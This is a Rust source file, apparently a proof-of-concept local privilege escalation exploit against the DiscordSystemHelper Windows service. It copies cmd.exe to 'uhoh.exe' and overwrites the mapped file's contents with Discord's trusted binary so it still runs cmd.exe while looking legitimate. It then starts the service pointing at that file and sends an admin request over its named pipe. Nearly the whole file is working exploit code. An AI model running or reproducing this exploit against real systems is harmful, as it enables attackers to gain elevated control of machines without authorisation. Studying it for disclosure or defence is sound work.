mod pipes;
mod services;

use std::{
    fs::File,
    io::Error,
    os::windows::io::AsRawHandle,
    path::Path,
    ptr::null_mut,
    time::{Duration, Instant},
};

use ntapi::{ntmmapi::NtCreateSection, ntobapi::NtClose};
use windows_sys::Win32::Foundation::RtlNtStatusToDosError;

use crate::{pipes::Pipe, services::ServiceManager};

const DISCORD_SYSTEM_HELPER_PATH: &str =
    "C:\\Program Files\\Common Files\\Discord\\Discord\\DiscordSystemHelper.exe";

fn main() {
    scopeguard::defer!({
        // Try to clean up file after failures
        _ = std::fs::remove_file("uhoh.exe");
    });

    // 1. Copy the image we want to execute to a writable location (this can be anything)
    if let Err(why) = std::fs::copy("C:\\Windows\\System32\\cmd.exe", "uhoh.exe") {
        eprintln!("Failed to copy file to destination: {why}");
        return;
    }

    // 2. Open the target image with write access
    let mut file = match File::options().read(true).write(true).open("uhoh.exe") {
        Ok(file) => file,
        Err(why) => {
            eprintln!("Failed to open writable handle to target file: {why}");
            return;
        }
    };

    // 3. Open the "trusted" binary so we can copy it's contents to the target image after mapping it
    let mut source_file = match File::options().read(true).open(DISCORD_SYSTEM_HELPER_PATH) {
        Ok(file) => file,
        Err(why) => {
            eprintln!("Failed to open trusted file for reading: {why}");
            return;
        }
    };

    // 4. Map the target image
    let mut section = null_mut();
    unsafe {
        let status = NtCreateSection(
            &mut section,
            0xF001F,
            null_mut(),
            null_mut(),
            0x2,
            0x1000000,
            file.as_raw_handle() as *mut _,
        );

        if status != 0 {
            eprintln!(
                "Failed to map target image: {}",
                std::io::Error::from_raw_os_error(RtlNtStatusToDosError(status) as i32)
            );

            return;
        }
    }

    scopeguard::defer!(unsafe {
        NtClose(section);
    });

    // 5. Copy the contents of the trusted binary to the target file
    if let Err(why) = std::io::copy(&mut source_file, &mut file) {
        eprintln!("Failed to overwrite target file: {why}");
        return;
    }

    // We no longer need the open file handles
    drop(source_file);
    drop(file);

    // From this point forwards executing the "uhoh.exe" binary will launch command prompt,
    // even though the actual contents of the file make it seem like it is "DiscordSystemHelper.exe"

    // Retrieve full path to our "uhoh.exe" to give to the system service
    let full_path = Path::new("uhoh.exe")
        .canonicalize()
        .expect("failed to canonicalize path")
        .into_string()
        .expect("illegal path");
    let exe_param = format!("--exe={}", full_path.trim_prefix("\\\\?\\"));

    // Start the "DiscordSystemHelper" service
    let scm = match ServiceManager::connect() {
        Ok(scm) => scm,
        Err(why) => {
            eprintln!("Failed to open SCM: {}", to_io_error(why));
            return;
        }
    };

    if let Err(why) = scm.start_service("DiscordSystemHelper", &["--pipe=relaunch-lpe", &exe_param])
    {
        eprintln!("Failed to start the system service: {}", to_io_error(why));
        return;
    }

    // Perform the LPE
    let now = Instant::now();
    let pipe = loop {
        let Ok(pipe) =
            Pipe::connect_client("\\\\.\\pipe\\discord-system-helper-relaunch-lpe", 0x10000)
        else {
            if now.elapsed().as_secs() > 5 {
                eprintln!("Connecting to system helper service timed out");
                return;
            }

            std::thread::sleep(Duration::from_millis(10));
            continue;
        };

        break pipe;
    };

    if let Err(why) = pipe.write_all(b"{\"ClientAdminRequest\":{\"version\":1}}") {
        eprintln!("Failed to write to system service: {}", to_io_error(why));
        return;
    }

    // Wait for response
    let mut buf = [0; 1024];
    let n = match pipe.read(&mut buf) {
        Ok(n) => n.bytes_read(),
        Err(why) => {
            eprintln!(
                "Failed to read response from system service: {}",
                to_io_error(why)
            );
            eprintln!("Exploitation might still have succeeded though");

            return;
        }
    };

    println!("{}", String::from_utf8_lossy(&buf[..n]));
}

fn to_io_error(code: u32) -> Error {
    Error::from_raw_os_error(code as i32)
}
